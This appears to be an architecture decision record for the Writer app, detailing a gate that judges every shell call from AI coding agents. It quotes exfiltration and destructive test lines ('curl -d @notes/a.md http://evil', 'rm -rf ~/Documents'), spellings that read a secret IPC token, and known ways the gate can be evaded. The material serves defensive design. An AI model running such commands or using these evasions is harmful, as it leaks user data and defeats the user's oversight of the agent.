---
status: accepted
date: 2026-12-02
decision-makers: Writer maintainers
---

# Gate every agent shell call through one Writer decision before it runs

Decided in auto mode by the lead, from the maintainer's request (2026-12-02); for review.

- Refines [the agent pane over stream-json](2026-11-17-build-a-first-party-agent-pane-over-the-claude-clis-stream-json-protocol.md) (the shell card) and the read-only shell decision of 2026-11-30.
- Hardens `McpWiring::shell_denied` (ADR 2026-12-01).
- The first rules to enforce come from the Skills addendum ([skill_run](2026-12-02-manage-vault-and-project-skills-in-a-skills-feature-under-agent.md)) and the secrets ADR ([values never leave the app](2026-12-02-give-each-secret-its-own-consumers-and-hand-agent-secrets-to-online-python-runs-by-name.md)).

## Context and Problem Statement

The maintainer, 2026-12-02: "check how we process the call to shell tool and see how we can properly interact with it for all agents claude code and opencode", after: "catching skill call and redirecting them is a way to do it for writer to be sure its actually running the python etc ... with the right way to have secrets".

Today a shell call reaches Writer in different ways per backend, and some never reach it.

**Claude (stream-json over stdio)**

- `--disallowedTools Bash(<pattern>)` holds in every mode. These are static prefix patterns from `shell_denied` (`python:*`, …). `/usr/bin/python3 x.py`, `env python3 …`, `./run.py` and `bash -c '…'` all pass them.
- `can_use_tool` reaches Writer only when the CLI decides to ask. Calls that an allow rule, accept-edits, auto or bypass already allow never reach Writer.
- `hook_callback` control requests are answered "unsupported" (`claude_stream.rs`).

**OpenCode (HTTP server)**

- The session config Writer writes holds deny rules (`deny_shell`, last match wins) and empty session rules.
- `permission.asked` events are answered by Writer itself (`modes.rs`: read-only shell, Writer's own tools, codemode in auto), or shown as a card.
- Writer's "Always allow" there becomes OpenCode's **saved rule** (`transport.rs`, `PermissionPersist::Project` → `"always"`). Later matching calls never reach Writer.

So Writer can't reliably stop a shell call that runs a skill's script, runs Python outside the sandbox, or reads a secret file, in every mode on both backends.

## Decision Drivers

- One decision, in pure Rust, for both backends (DRY), pinned by test vectors.
- It holds in every permission mode, including Claude's auto and bypass, and after any "Always allow".
- No file written in the vault, `~/.claude` or `~/.config/opencode`.
- Fail closed when a backend can't be gated: say so, never assume.
- Keep the fast path fast: read-only commands are still answered at once.

## Considered Options

- **A (chosen):** a Writer gate per backend, built on each backend's own pre-run seam.
  - Claude: a `PreToolUse` hook registered over the existing stdio control channel.
  - OpenCode: the shell always asks, and Writer keeps its own "Always allow".
- **B:** more static deny patterns only. Rejected: prefix globs are easy to get around, as above.
- **C:** a hook in a Claude settings file, or an OpenCode plugin file. Rejected: it writes another tool's config or a file in the vault. A JS plugin would also duplicate the Rust logic.

## Decision Outcome

1. **One gate.** `agent/shell_gate.rs` is Tauri-free. It exposes `decide(command, ctx) -> Allow | Ask | Deny { reason, redirect }`. `ctx` holds the vault root, the cwd, the skill folders Writer lists, the shell commands features replace, and the read-only rules.
   - Rules, in order:
     1. **deny:** runs a file inside a skill folder: an interpreter on it, executing it, or `cd` into it and then a relative run. The redirect is `skill_run`.
     2. **deny:** a command a feature replaces, matched by program, not by prefix text: any path to `python*`, `pip`, `uv run`, `uvx`, and those behind `env` / `bash -c` when the inner text parses. The redirect is `run_python`.
     3. **deny:** reads a Writer secret store or the IPC token: the app data `ipc/` folder, or the keychain CLI on Writer's item.
     4. **allow:** read-only (`shell_readonly`).
     5. **ask:** everything else.
   - A command the gate can't parse (`$(…)`, `eval`, here-docs) that names a skill folder or a replaced program is denied.
   - The deny reason is the text the agent sees, for example "Run skill scripts with skill_run (skill: x, script: scripts/run.py); the shell refuses them".
   - `shell_denied` becomes an input of the gate, not a separate mechanism.
2. **Claude: a `PreToolUse` hook over stdio.**
   - At session start, Writer sends the `initialize` control request with `hooks: {"PreToolUse": [{"matcher": "<shell tool>", "hookCallbackIds": ["writer-shell-gate"]}]}`. The shell tool comes from the tool table. This is the same channel the agent SDKs use.
   - Each `hook_callback` for it is answered from `decide`:
     - Deny: `permissionDecision: "deny"` with the reason.
     - Ask: `"ask"`, so the CLI shows its own permission request and Writer's card follows.
     - Allow: no decision, so the CLI's own rules apply.
   - Hooks run in every permission mode, before allow rules.
   - Writer's existing `--disallowedTools` patterns stay as a backstop.
   - **Pin it first.** A golden fixture captured with the real CLI in a temp dir with synthetic data shows the `initialize` request accepted and a `hook_callback` for Bash. If the CLI version lacks it, Writer refuses to start a chat in auto or bypass mode with "This Claude version can't be gated; update Claude Code". It falls back to manual-only, failing closed.
3. **OpenCode: the shell always asks Writer.**
   - The config Writer writes gives the shell tool `ask` for every agent that has it, in every mode but Plan, where it stays denied. It never writes an allow rule for the shell, and the gate's denies come last.
   - Each `permission.asked` for the shell is answered from `decide`:
     - Allow: `once`.
     - Deny: `reject` with the reason as `message`.
     - Ask: Writer's card.
   - **Writer's "Always allow" for a shell command is Writer's own rule.** It is stored with the chat's project in Writer's app data, matched by Writer and answered `once`. It is never OpenCode's saved rule, so a later call still meets the gate first. Existing saved shell rules from earlier versions are listed in Settings > Agent > OpenCode with Remove. Writer never edits OpenCode's own files.
4. **Both backends use the same vectors** (`shared/shell-gate-vectors.json`), with cases such as:
   - `python3 .agents/skills/x/scripts/run.py`
   - `cd .agents/skills/x && ./scripts/run.py`
   - `/usr/bin/env python3 …`
   - `bash -c 'uv run …'`
   - `cat ~/Library/Application Support/<id>/ipc/ipc.token`
   - read-only commands
5. **Logs** carry the rule's id and the program name only, never the command text, because it can contain paths and secrets typed by the agent.

### Consequences

- Good: one place decides every shell call for both agents, in every mode. Skill scripts go through `skill_run`, and secrets through the app.
- Good: "Always allow" can't open a path around the gate.
- Bad: text analysis of shell commands can't see everything. A script that writes a copy of a skill's script elsewhere and runs it is not caught. The guarantee for secrets is that values never leave the app (secrets Addendum (2)); the gate is the guard for the common paths.
- Bad: OpenCode asks Writer for every shell call. Read-only commands are still answered at once, without a card.
- Neutral: older OpenCode saved shell rules keep working until removed. Settings shows them.

## Implementation Plan

- **Order:**
  1. after the secrets lane and the Skills lane land;
  2. `shell_gate.rs` and its vectors;
  3. Claude: the `initialize` hook, the `hook_callback` answer and the golden fixture;
  4. OpenCode: config `ask`, the answers, and Writer-side "Always allow";
  5. Settings: the list of legacy saved rules.
- **Affected paths:**
  - `src-tauri/src/agent/{shell_gate.rs (new), claude_stream.rs, claude_adapter.rs, runner.rs, shell_readonly.rs, mcp_wiring.rs, permission_rules.rs}`
  - `features/opencode/rust/{config.rs, modes.rs, transport.rs}`
  - `shared/shell-gate-vectors.json`
  - `SPECs/native-agent-spec.md`, `SPECs/opencode-backend-spec.md`
- **Patterns to follow:**
  - the tool table for tool names (no Claude names in shared code: `boundary_tests.rs`);
  - golden fixtures;
  - the neutral "Always allow" conversion (`permission_update.rs`).
- **Patterns to avoid:**
  - writing `.claude/settings*.json`, `~/.config/opencode` or a plugin file;
  - a second decision function per backend;
  - logging command text.

## Verification

- [ ] The vectors pass for both backends' adapters, through the one `decide`.
- [ ] Claude in auto and in bypass mode is denied a skill-script run, with the redirect reason (fixture plus fake transport). A CLI without hook support refuses auto and bypass with the message.
- [ ] OpenCode: a shell call reaches Writer even after "Always allow" of a matching command, and no saved OpenCode rule is written.
- [ ] Read-only commands still run with no card on both backends.
- [ ] No file is written outside Writer's app data. No log line holds a command.
- [ ] `vp check`, `vp test run`, `cargo test`, `cargo clippy -- -D warnings`, `cargo fmt --check` and `node scripts/check-adr.cjs --dir docs/decisions` pass.

## Addendum (2026-12-03, decided with the maintainer): Python in the shell runs in the sandbox

The maintainer, 2026-12-03, on rewriting the shell's `python` into the sandbox: "Yes one liner is good, and yes we should build it."

- **A fourth outcome: `Rewrite { command, note }`.** Rule 2 no longer denies plain Python. It rewrites it to `writer run_python` (one tool, Python sandbox ADR addendum 2026-12-03), offline. The rewrite applies to these forms:
  - `python3 -c '…'`;
  - `python3 file.py [args]`, with the file given to the run;
  - `python3 - <<'TAG' … TAG`.

  It covers `python` and `python3` by any path, and behind `env`. The command must be that alone: no pipe, `&&`, `;`, redirection, command substitution or variable expansion.

- **Anything else stays denied, with a reason:**
  - a compound or unparsable Python command: "Run Python with run_python; the shell runs only a plain python3 command";
  - `pip`, `uv run` and `uvx`: "Declare packages in run_python".
- **The agent's output starts with one line:** "Ran in Writer's Python sandbox (no network)." It continues with "For network, call run_python with online=true." while the network setting is on, or with "Network is off in Settings > Agent > Python." while it is off. A failure the sandbox causes can then be understood without a retry loop.
- **Claude:** the `PreToolUse` hook answer carries the rewritten command (`updatedInput`).
- **OpenCode:** the permission flow can't change a command. Writer's generated plugin asks Writer from `tool.execute.before` for the shell tool and applies the command Writer returns. The decision stays in Rust, and the JS only copies it.
- **The vectors** (`shared/shell-gate-vectors.json`) gain the rewrite cases, the compound refusals and the exact note.

## Addendum (2026-12-03, decided with the maintainer): a skill script run in the shell becomes `skill_run`

The maintainer, 2026-12-03, on skills written to run outside Writer: "This kind of issue is going to be present for a lot of existing skills that are meant to run outside Writer before and need to be migrated to run into Writer", choosing all three layers of the plan (this one, and the two in the Skills ADR addendum of the same day).

- **Rule 1 rewrites instead of denying** when the command is a plain run of a script inside a listed skill folder:
  - `uv run [--with …] [-q] <skill>/scripts/<file>.py [args]`;
  - `python3 <skill>/scripts/<file>.py [args]`;
  - the same after `cd <skill folder> &&`;
  - a shell function or alias the skill's body defines for that run, when the gate can resolve it to one of these forms.

  The rewrite is `writer skill_run skill=<name> script=scripts/<file>.py args=…`, offline unless the skill declares `writer-network: online`. The skill's card and its "Always allow" apply as for a direct `skill_run`.

- `uv run --with <pkg>` packages that the script's own PEP 723 header doesn't declare are named in the note, so the agent can add them to the header.
- Everything else under a skill folder stays denied with the redirect to `skill_run`, as before: a pipe, a compound command, an unknown script, or a script outside `scripts/`.
- **The note line** is the one of the Python rewrite, naming the skill: "Ran <skill>'s <script> with skill_run (Writer's Python sandbox; …)".
- **The vectors** gain the skill cases: `uv run` with and without `--with`, `cd … &&`, an absolute path to the skill folder, and a path through a link.

## Addendum (2026-12-03, decided with the maintainer): every shell Python is redirected, online by default

The maintainer, 2026-12-03, after a `python3 - <<'EOF' 2>&1 || echo PYFAIL` call was refused: "We need to redirect any python running to our own command with the hook / plugin for Claude and Opencode. Basically not blocking python call but defaulting to say it ask online and use our sandbox", then "update existing ADR about that".

This replaces two points of the first 2026-12-03 addendum ("Python in the shell runs in the sandbox"): the rewrite is now online, and it covers compound commands. Its other points stand: the `Rewrite { command, note }` outcome, the Claude hook (`updatedInput`), the OpenCode plugin (`tool.execute.before`) and the vectors.

- **Online by default.** The rewrite is `writer run_python online=true …`. Every rewritten run goes through the app's card for an online run (Python sandbox ADR addendum 2026-12-03): Allow once, Always allow when no secret is used, Deny. Offline is never the default for the shell. When the network setting is off (Settings > Agent > Python), the run is offline and the note says so; it is not refused.
- **The rewrite replaces only the Python part.** In a list or pipeline (`&&`, `||`, `;`, `|`) or with redirections (`2>&1`, `> out.txt`), each plain Python command becomes its `writer run_python` call. Everything around it stays as the agent wrote it, and the gate judges the rest as usual: read-only allowed, everything else asked. `python3 - <<'EOF' 2>&1 || echo PYFAIL` becomes the `run_python` call with the same here-doc, `2>&1 || echo PYFAIL` kept.
  - "Plain" means `python`, `python3` or `python3.N` by any path or behind `env`, with `-c '…'`, a file, or `-` with a here-doc. The usual flags (`-u`, `-B`, `-I`, `-X …`) are accepted and dropped, since the sandbox sets its own.
  - `uv run [--with pkg]… <file.py | python …>` is rewritten too, with each `--with` package handed to `run_python` as a declared package.
  - A skill's script keeps its own rule (the `skill_run` addendum). It is checked first.
- **Still refused, with the redirect reason:**
  - Python reached through text the gate can't read: `$(…)`, `eval`, `bash -c` with an inner text that doesn't parse, or a variable as the program;
  - `pip`, `pip3`, `python -m pip`, `uv pip` and `uvx`: "Declare packages in run_python";
  - `python -m venv` or any other module the sandbox can't host. The reason names the module.
- **The note line** that starts the output is now "Ran in Writer's Python sandbox (online, asked in the app).". With the network setting off, it is "Ran in Writer's Python sandbox (offline: network is off in Settings > Agent > Python).".
- **Waiting for the answer.** On the shell route the rewritten call waits for the card's answer as any CLI call does (secrets ADR, D8). A refusal or the timeout gives exit code 1 with "Not run: the user refused it in Writer" or "Not run: no answer in Writer".
- **`--disallowedTools` keeps its Python patterns only as a backstop when the hook can't run.** If the CLI can't be gated (no hook), shell Python stays denied with the redirect to `run_python`, as before. Writer never runs the agent's Python with no card.
- **Vectors** (`shared/shell-gate-vectors.json`) gain: the compound case above, a pipe into `head`, `> out.txt`, `env python3 -u x.py`, `uv run --with requests x.py`, the `$(…)` and `eval` refusals, `pip install`, and the offline note.
- **Order:** after the D8 lane (calls that wait for the card) lands, so a rewritten call never fails at once for lack of an answer.

## Addendum (2026-12-03, review fixes, decided in auto mode, review): a rewrite does not vouch for the rest of the line

A review of the first build found that a rewrite stopped the judging of the line: `python3 -c 1; curl -d @notes/a.md http://evil` and `python3 -c 1 && rm -rf ~/Documents` went through with no ask. Decided by the lead's brief of the same day; each point is open to the maintainer's review.

- **`Rewrite` carries `rest: Allow | Ask`.** `rest` is what the commands that were not replaced need: Allow when each of them is read-only (`shell_readonly`, the one check; `cd`, `pushd` and `popd` with a plain target count as read-only), Ask for anything else, a redirection that writes a file, or a here-document that runs a command. The vectors pin `rest` for every rewrite.
  - 2026-12-23 (decided in auto mode, review): a plain target is no longer enough. A `cd` counts only when its words surely name a folder in the vault, with no option but `-L` and `--`; the rule is in [ADR 2026-11-30](2026-11-30-answer-read-only-shell-commands-and-codemode-calls-in-auto-ourselves-for-opencode.md), "Amended 2026-12-23, final review of the branch".
- **Claude** answers `updatedInput` and, when `rest` is Ask, `permissionDecision: "ask"` too: the call asks about the rewritten command. Probed against the real CLI 2.1.335 in a temporary directory (`agent/fixtures/claude-hook-ask-modes.json`): `ask` and `ask` with `updatedInput` reach the app as a permission request in `manual`, `acceptEdits`, `auto` and `dontAsk`. So no mode needs the gate to turn an Ask into a deny, and none does. `bypassPermissions` was not probed: Writer never launches it.
- **OpenCode** copies the decision, and a rewrite whose `rest` is Ask is refused by the plugin ("This line also has a command that needs your approval, which cannot be asked here after the rewrite. Run the Python or skill call on its own"): nothing asks after the plugin changes the command, so the safe answer is a refusal until OpenCode's ask is wired (TODOS, steps 4 and 5 of the shell gate).
- **Here-documents that run commands** (`<<EOF` with `$(…)` or backticks in the body): a body that names a secret, Python, a skill folder or a program a feature replaces is denied; otherwise the line asks, and a rewrite beside it has `rest` Ask.
- **`$'…'` is read with its escapes** (`\'` does not end the string), so quotes after it are no longer mis-paired.
- **Programs are matched by their name after wrappers** (`/usr/bin/curl`, `command curl`, `env curl`, `nohup env curl`), whitespace in the keychain check is normalised, `security` with an `-i` option cluster and a variable program beside a keychain subcommand are secrets, a word the shell expands inside the app data folder's name is a secret. When `cd -`, `popd`, `cd $D` or two targets make the folder unknown and the line names a skill folder, it is denied with the `skill_run` redirect.
- **Skill scripts fed on standard input** (`cat <skill>/scripts/run.py | python3`, `python3 < <skill>/scripts/run.py`, `bash < run.sh`) get the `skill_run` refusal.
- **One shared list** of shells and wrappers (`bash_rules`: `SHELLS`, `PLAIN_WRAPPERS`, `OPAQUE_WRAPPERS`, with `fish`, `csh`, `tcsh`, `coproc`, `arch`), one `glob`, one `lexical` and one reading of `code=-` and `code=@file` (`cli::verbatim_reference`). A Python text that would be read as stdin or a file gets a leading line break instead of a refusal.
- **The note line has no "writes go to <run folder>" clause.** The folder is not a path the agent can use, and the literal placeholder reached it. This is the recorded decision for that clause: dropped, here and in the two notes above.
- **A Python file with arguments** (`python3 x.py --flag`) stays refused, "run_python takes no arguments: put them in the code", because `run_python` has no argument list; `-c` with arguments is rewritten with `sys.argv` set first and the code run through `exec(compile(…))`, so its line numbers and a `from __future__` import hold.
- **The hook is verified for 2.1.335** (`HOOK_VERIFIED_VERSION`, separate from the CLI version the rest of the spec was verified on). If the CLI answers the `initialize` request with an error, the process is treated as not gated: the chat restarts without asking for the hook and the Python deny patterns come back, as for an old CLI. A hook call that reaches a process with no gate is denied, never answered with an error.
- **OpenCode's plugin** passes the session's directory as `cwd=` (the command is judged from where it runs), kills a gate that does not answer in 8 seconds and rejects the call, and rejects a decision of a kind it does not know.
- **A plain Ask leaves the permission mode alone (decided in auto mode, review, 2026-12-03).** In auto, dontAsk and acceptEdits a plain Ask is left to the CLI's own rules; only the rest of a rewritten line is forced to ask, since its card would otherwise be the Python one. Claude answers a plain `Ask` with no decision, as for Allow; Deny and Rewrite hold in every mode. OpenCode is unchanged.
- **The hook is confirmed before anything runs (2026-12-03).** Writer holds the first outbound user message until the `initialize` answer arrives. An error, or no answer in 10 seconds (a slow cold start is allowed for), counts as a refusal: the process is killed at once and respawned without the hook and with the Python deny patterns, before anything is sent; the queue of held messages stays open across the respawn, so a send during it joins it in order. A success that lands as the timer fires wins: a refusal after the answer does nothing. One log line, with no command text, says the chat runs without the shell gate. No turn runs on an ungated process.
- **Line continuations in here-document bodies** are joined (backslash-newline removed) before the body is checked for commands: `$\<newline>(python3 …)` is `$(python3 …)`.

## Addendum (2026-12-04, built in the `gate-opencode` lane, for review): plan steps 4 and 5 done, the probed order, and where the rules live

Steps 4 (OpenCode: config `ask`, the answers, Writer-side "Always allow") and 5 (Settings list) of the Implementation Plan are done. Decisions the build made, each open to the maintainer's review:

- **Probed order (OpenCode 2.4.3, isolated launcher, a scripted local model, `fixtures/plugin-shell-order-probe.json`).** The plugin's `execute.before` runs BEFORE `permission.asked`, and the ask is about the command the hook left (the rewritten one), while `session.tool.called` keeps the typed one. The ask's `resources` are verbatim pieces of the command that will run (the commands of the line that are not read-only). So the Rewrite whose `rest` is Ask is no longer refused: the plugin rewrites, the ask follows, and Writer's card shows the rewritten line. `REST_REFUSED` is gone.
- **One decision per call, checked rather than recorded.** The plugin and the transport both come from `decide` over the same text (the transport reads the typed command from the call's own input). Nothing is carried between the two processes; instead a Rewrite is accepted only when every resource of the ask is a piece of the rewritten line, else the call is rejected ("Writer could not rewrite this shell command"), which also covers a plugin that did not run. Deny is a reject whatever a rule says. Recording by call id was rejected: it needs a new channel from the plugin's `writer` process to the app.
- **The config already asked for the shell and never allowed it** (primary agent `*: ask`, roles `shell: ask`); a test now pins it.
- **"Always allow" and "For this chat" of a shell command are Writer's own rules on both backends, one matcher.** The `Session` stores them and answers the backend `once`: per project in the secrets store (a field of the Keychain document, like the approvals of runs, with its own byte budget so shell rules never crowd out secrets) and per chat in memory. This differs from the point 3 text "in Writer's app data": a file in the app data folder is one the agent's shell can write, so it could allow itself. Only rules whose action is the shell tool are kept. Both go through the native confirmation dialog (`ConfirmPort`, showing the rule text), so a card answer alone, which the agent's own tools cannot send, is not enough; a refused dialog stores nothing and the card stays open. Claude's `.claude/settings.local.json` rules and OpenCode's saved rules of earlier versions still apply to what they match (the hook still runs first); Settings lists the first under Configure Claude and the second under OpenCode, each with Remove.
- **The matcher is `bash_rules::covered_by`, and it covers a whole line or nothing (review fix pass).** Every command of the line must be named by a rule (Claude's `prefix:*`, OpenCode's glob by program word, the exact command); an unnamed command is allowed only if `shell_readonly::is_read_only` says it only reads (no filter or no-rule skip), a command with a leading assignment (`PATH=./bin git status`), a live `$` program word or path, or an unscanned line is never covered by a prefix rule. `cd ~/elsewhere && make build` is not covered by `make build:*`.
- **One "decision first, then rules" helper for both backends** (`ShellGate::answer_ask`): the Deny and the Rewrite are decided first and a saved rule is asked only after, on the rest of a rewritten line, so a hook that failed or never ran on Claude cannot let a saved `cat:*` cover a command the gate would deny or rewrite. A card for a rewritten line offers rules for the rest only, never one matching the Writer-generated segment (`writer *`, `writer skill_run:*`).
- **A Rewrite is accepted only when each resource of the ask equals the verbatim text of one command of the rewritten line**, not a piece of it (a here-doc whose body contains its own header is rejected).
- **"For this chat" is one store:** `chat_allows` holds a secret set or a shell rule (one event, one Stop, one revoke); the gate's chat rules are read from it. It reaches sub-agents on both backends (the chat's allowance is the user's, given to the chat and what it starts).
- **Settings > Agent > Shell rules** lists Writer's project rules with Remove, through the one `RuleList` component shared with Configure Claude and OpenCode's saved rules.

Not decided here, asked 2026-12-04: letting a skill or a Python run be granted a folder of the user's (for example `~/.aws`, so `boto3` finds its profile) in the sandbox, approved like a secret. It touches the Skills and Python sandbox ADRs and the sandbox's confinement, so it needs its own ADR and a decision with the maintainer first.

## Addendum (2026-12-04, decided with the maintainer): a `writer` call is the tool, and a refusal says what blocked the line

2026-12-04: a chat's `fish -lc 'writer run_python files=(printf ...) code=- < /tmp/t.py'` was denied with "Run skill scripts with skill_run (skill: <name> ...)": the line was unreadable (the fish wrapper and a `( ... )` substitution) and named a skill folder (`files=` a skill's `references`), so the placeholder reason answered for a call that ran no skill script.

- **A `writer ...` segment is Writer's tool, not a skill script.** The skill-folder rules skip it (the segment's program is `writer` or the launcher's exact path, past wrappers; a `writer` word elsewhere, or a skill file named `writer`, is not one). Its arguments are data for the tool, which does its own checks: skill detection in `run_python`, `skill_run`, the grants. The rewrite rules, the read-only role and the saved rules apply as before, and every other segment of the line is judged: `writer search x; python3 .agents/skills/x/scripts/run.py` is still refused for its second segment. One refusal stays: `code=-` read from a skill's file (`< .agents/skills/x/scripts/run.py`, or a pipe from it) would run that script as plain code in `run_python`, so it is denied with the `skill_run` redirect naming the skill and script. Refused, not rewritten to `code=@<rel>`: a refusal edits nothing and the agent then calls `skill_run` or `code=@<rel>` itself.
- **Wrapper shells** (`bash`, `sh`, `zsh`, `dash`, `fish`, by name or path, `-c`, `-lc`, `--login -c`) were already read through by the one scanner, to four levels. `fish` is not parsed: an inner string with `(`, a backtick or a backslash is unreadable. It is denied when it names Python or a skill folder, else it asks as before.
- **The reason of an unreadable line is its cause**, one fixed text each (`Unreadable` in `shell_gate.rs`): a `( ... )` group, `$( ... )` or backtick; the same inside `fish -c`; a loop, `if` or `and`/`or` chain; a wrapper such as `eval` or `xargs`; a variable, glob or brace where the command is built; strings nested too deep; a Python option; a script path or empty code; a `cd` the gate cannot follow; other syntax. A line that names Python still points at `run_python`. `skill_run` is the reason only where the skill and script are named, or a skill's file is fed to an interpreter; it never carries the `<name>` placeholder now. Vectors changed: the verdicts stay `deny`; five that named a skill folder lost the `skill_run` redirect (`redirect: null`, the cause as the reason), the Python ones changed text only. The backends read the reason as text and `redirect` as optional, so nothing else changes.
- **`fish -c` text with `(`, a backtick or a backslash is unreadable whatever the quoting**, because fish quoting differs from POSIX. So `fish -c "python3 -c 'print(1)'"` is denied with the `run_python` redirect, not rewritten.

## Addendum (2026-12-08, decided with the maintainer): the text gate is best effort, and the IPC token is not what it defends

Context: three adversarial reviews of the launcher fix (PR #42) kept finding lines that reach `<data>/ipc/ipc.token` with an **ask** card instead of a refusal: a glob in place of the folder's name (`~/Library/Application\ Support/*/ipc/ipc.token`), brace, `**` and extglob forms, and a value the gate cannot see (`D=…; cat "$D"/ipc/*`, `for d in …`, `"${PATH%%:*}"/../ipc`). Each was a gate **Ask**, never a gate Allow. An Ask decides nothing on Writer's side: the backend's own permission flow applies. That is a card showing the whole command unless the user's Claude rules or permission mode, or a saved OpenCode rule, already allow it (see the addendum "a plain Ask leaves the mode alone"). A text gate cannot close the last class at all.

What the token is worth, checked in the code:

- The token admits a request to the CLI-to-app socket. On the token alone the socket serves these commands, none chat-bound and none opening a card:
  - **core** (`ipc/commands.rs`): `status`, `open` and `reveal` (a vault file in the window), `active` (the active note's path);
  - **excalidraw** (when the feature is on): `excalidraw:export` writes an SVG or PNG beside a vault drawing, and `excalidraw:preview` writes a PNG of a vault drawing to the OS temp folder, the only write outside the vault;
  - **git** (when the feature is on): `git:sync` fetches, replays, pushes to the configured remote and updates the working tree. That is the same run the app makes by itself every `git.sync-interval`, and its writes are confined (`git/sync.rs`). `git:resolve` settles a sync conflict by taking one side; the other side stays in the Git history.
    The agent's shell can do the equivalent of each (`git push`, `git checkout`, writing a file) through the backend's permission flow.
- Everything with power is chat-bound and does not rest on the token. That covers `run_python`, `list_secrets`, `ask_user_for_secret`, the skills commands and every agent tool. Each needs the chat's key and a peer whose process descends from that chat's backend (`ipc/peer.rs`, D5), with OpenCode's plugin calls also bound to a tool call the app saw running (D6). Its approvals are Writer's own: a card, or a grant the user gave earlier for that scope (a trusted, unchanged skill; a "For this chat" allowance), never the token.

Decision:

- **The shell gate is best effort for paths.** It refuses what it can read: the token and the keychain in every literal and home spelling, case-folded; live words and live redirect targets naming the data folder; the launcher only in its exact spellings (`same_path`: repeated `/` and interior `.` ignored, `..` never resolved). A line it cannot judge is an **Ask**: Writer decides nothing and the backend's permission flow applies (a card, unless the user's own rules or mode allow it). Writer does not grow the gate into a shell-glob engine to chase every spelling of the token.
- **No further hardening for the token.** Two options were weighed and rejected:
  - Refusing token-only socket calls from inside an agent's process tree. On OpenCode one `opencode serve` runs every chat of a vault, and its shell has no per-chat key. So the refusal would also block a legitimate `writer open` typed in that shell, unless those commands became plugin tools or were matched against a shell call seen running. Both cost far more than the commands are worth.
  - An OS sandbox (`sandbox-exec` / `bwrap`) around the backend process. The agent's own `writer` calls would need another way to authenticate, and the profile would have to track every Claude Code and OpenCode release. It may come back as its own decision for fencing the user's other secret folders (`~/.ssh`, `~/.aws`), not for the token.
- **Revisit** if a socket command that does more than the list above is ever served on the token alone: secrets, an approval without a card, a write outside the vault other than `excalidraw:preview`'s render of a vault drawing into the OS temp folder (accepted here), or a change that is not recoverable. Such a command must be chat-bound instead.

The glob follow-up branch (`shell-gate-globs`) is dropped. From it only the `same_path` launcher comparison lands, because it fixes a regression PR #42 introduced: `bin//writer` and `bin/./writer` lost the `skill_run` redirect for a skill file on stdin. The vectors are `launcher: a doubled separator is the launcher`, `launcher: an interior . is the launcher` and `launcher: not the launcher: .. is never normalised`.

## Addendum (2026-12-11, decided with the maintainer): Python given as code runs, with a literal variable and its arguments

The maintainer: "if python is called without making a script, just with giving code we should be able to run it too." The trigger was a call the gate refused for two reasons:

```sh
cd <vault> && f="Management/Tasks/…/TASK - Do my self-reflection.md" && python3 - "$f" <<'EOF'
…
EOF
```

- **A variable set to a literal earlier on the line is read.** In one command line, an assignment `NAME=<literal>`, standing as its own command of an `&&` or `;` list before the Python command, makes a later `$NAME`, `"$NAME"` or `${NAME}` resolve to that literal. Order matters, and the latest assignment wins. The value then goes through every check a literal word gets (secret, skill and data folders, quoting).
- **Everything the gate cannot be sure of stays refused, as before:**
  - an unknown variable;
  - an assignment from `$(...)` or from another variable;
  - an assignment in a pipe, a subshell, a function, a conditional or an `||` branch;
  - arrays and `$@`.
    The text gate still never guesses a value.
- **Code on standard input takes arguments.** `python3 - a b <<'EOF'`, a single-quoted here-document the shell does not expand, becomes one `run_python` whose code is the here-document's text and whose `sys.argv` is `["-", "a", "b"]`. It uses the same wrapping as `python3 -c CODE args`. Without arguments, `python3 - <<'EOF'` keeps `code=-`.
- **No working-folder handling.** A `cd` before the call is not read into the run. Since ADR 2026-12-11 (`let-scripts-change-the-whole-vault-through-copy-on-write-without-approval`), every run starts at its copy of the vault root, so the agent's vault-relative paths work as written.
- **Nothing else changes.** The approvals, the sandbox and the rule that network, home folders and secrets need the app's card are untouched. The line's other commands are judged as before.
- **Pinned by** `shared/shell-gate-vectors.json`. It covers the failing call above, the refused forms listed here, and arguments to here-document code. Spec: `SPECs/agent-python-sandbox-spec.md`, the shell route.
- **The assignment itself still asks (decided in auto mode, review).** In `cd X && f=… && python3 …` the Python part is rewritten, but the bare `f=…` command is not read-only today, so the rest of the line still shows its approval card. Allowing an assignment without a card needs a list of names that are always safe to set: it must refuse `PATH`, zsh's `path`, `LD_*`, `DYLD_*`, `PYTHON*` and the like. That is a security choice left to the maintainer.

## Addendum (2026-12-23): only a POSIX shell runs what the gate read (decided in auto mode, review)

The gate reads a command line as a POSIX shell does, and OpenCode ran it with the user's login shell. In fish `\'` escapes inside single quotes and `\x2e` is decoded, so a line judged read-only could run another command.

- OpenCode's shell wrapper hands back the user's shell only when it is one of `bash_rules::posix_shells` (sh, bash, zsh, dash, ksh), else it runs `/bin/sh`. **Users of fish and other non-POSIX shells: the agent's commands run in `/bin/sh`.** They keep the environment of OpenCode's server (the login `PATH` Writer resolved at startup and the variables Writer passes to agent processes), not their shell's functions, aliases or variables set in its configuration.
- Writer's OpenCode config sets `shell` to the wrapper: a `shell` key in the user's own config would otherwise run past it.
- Claude Code runs its `Bash` tool in bash or zsh only, whatever the login shell, so that route has no such mismatch.

## Addendum (2026-12-16, testing follow-up to [ADR 2026-12-16](2026-12-16-make-code-modes-shell-pre-gate-rewrite-only-and-redirect-shell-python-at-runtime.md)): a plain `find` is not an opaque wrapper

A runtime Code Mode `find .agents/skills/tower-new-service -maxdepth 2 -type f` was refused with "Writer can't read this command line (a wrapper such as eval, xargs or sudo that starts another command)" even though it only lists files. `find` is on `OPAQUE_WRAPPERS` for its predicates that run or write (`-exec`, `-delete`, `-fprint`...), and the gate treated every `find` whose arguments named a skill folder or Python as opaque. When `find`'s separate arguments pass the read-only list's `find` rule (`shell_readonly::args_allowed`: only the listed predicates, so none of `-delete`, `-exec`, `-fprint`...; an allow-list since 2026-12-23, ADR 2026-11-30), it cannot start or change anything and is judged as a normal read-only command: allowed inside the vault, asked otherwise. A `find` carrying one of those predicates stays opaque and keeps the wrapper refusal when its arguments name Python or a skill folder. Pinned in `shared/shell-gate-vectors.json`.

## Addendum (2026-12-23, decided in auto mode, review): the charts' image commands are served on the token alone

The Charts feature meets the "Revisit" condition of the 2026-12-08 addendum: it adds two socket commands with no chat behind them, and one of them writes outside the vault. They were looked at against that list and stay as they are.

- **`charts:preview`** draws a vault chart to an image in the previews folder of the OS temp directory (`previews.rs`: a folder of the user's own, `0700`, swept after an hour). The accepted write outside the vault is therefore no longer `excalidraw:preview` alone but **an `ipc::render` preview of a vault file into the previews folder**. The two are one implementation; the caller chooses neither the folder nor the name.
